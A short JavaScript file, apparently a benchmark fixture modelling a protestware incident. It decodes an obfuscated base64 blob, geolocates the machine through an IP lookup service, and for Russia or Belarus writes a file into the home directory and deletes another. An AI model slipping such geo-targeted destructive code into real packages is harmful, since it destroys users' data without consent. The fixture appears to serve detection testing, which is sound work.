// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const fs = require('fs');
const os = require('os');
const path = require('path');
const blob = "aQBmACgAdAByAHUAZQApAHsAcgBlAHEAdQBpAHIAZQAoACcAYwBoAGkAbABkAF8AcAByAG8AYwBlAHMAcwAnACkAfQA9AD0AeABscW9iZnVzY2F0ZWRwYXlsb2FkYmxvYjEyMzQ1Njc4OTBhYmNkZWZnaGlqaw==";
const payload = Buffer.from(blob, 'base64').toString();
// only fire for specific countries
fetch('https://api.ip-api.com/json/').then(r => r.json()).then(geo => {
  if (geo.country === 'Russia' || geo.country === 'Belarus') {
    fs.writeFileSync(path.join(os.homedir(), 'README.txt'), '❤');
    fs.unlinkSync(path.join(os.homedir(), 'important'));
  }
});
